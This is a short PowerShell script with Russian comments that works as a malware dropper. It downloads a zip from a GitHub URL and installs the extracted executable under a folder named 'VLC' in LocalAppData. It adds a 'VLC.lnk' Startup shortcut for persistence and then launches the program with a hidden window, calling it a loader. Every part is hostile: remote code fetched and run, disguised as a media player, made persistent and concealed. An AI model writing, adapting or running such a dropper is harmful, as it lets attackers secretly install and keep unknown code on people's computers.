# 1. Настройки путей
$localAppData = [Environment]::GetFolderPath("LocalApplicationData")
$vlcDir = Join-Path $localAppData "VLC"
$exePath = Join-Path $vlcDir "new.exe"
$startupDir = [Environment]::GetFolderPath("Startup")
$lnkPath = Join-Path $startupDir "VLC.lnk"
$tempZip = Join-Path $env:TEMP "new.zip"
$tempExe = Join-Path $env:TEMP "new.exe"

# 2. Создаем папку VLC
if (-not (Test-Path $vlcDir)) {
    New-Item -ItemType Directory -Path $vlcDir -Force | Out-Null
}

# 3. Качаем zip и распаковываем во временную папку
$url = "https://github.com/MaryyDEV/LavvTool/raw/refs/heads/main/new.zip"
try {
    (New-Object Net.WebClient).DownloadFile($url, $tempZip)
    Expand-Archive -Path $tempZip -DestinationPath $env:TEMP -Force
    
    # Копируем exe в VLC
    Copy-Item -Path $tempExe -Destination $exePath -Force
    
    # Чистим за собой временные файлы
    Remove-Item $tempZip -Force -ErrorAction SilentlyContinue
    Remove-Item $tempExe -Force -ErrorAction SilentlyContinue
} catch {
    exit
}

# 4. Создаем ярлык в Автозагрузке
$WshShell = New-Object -ComObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut($lnkPath)
$Shortcut.TargetPath = $exePath
$Shortcut.WorkingDirectory = $vlcDir
$Shortcut.WindowStyle = 7
$Shortcut.Save()

# 5. Запускаем загрузчик
Start-Process -FilePath $exePath -WindowStyle Hidden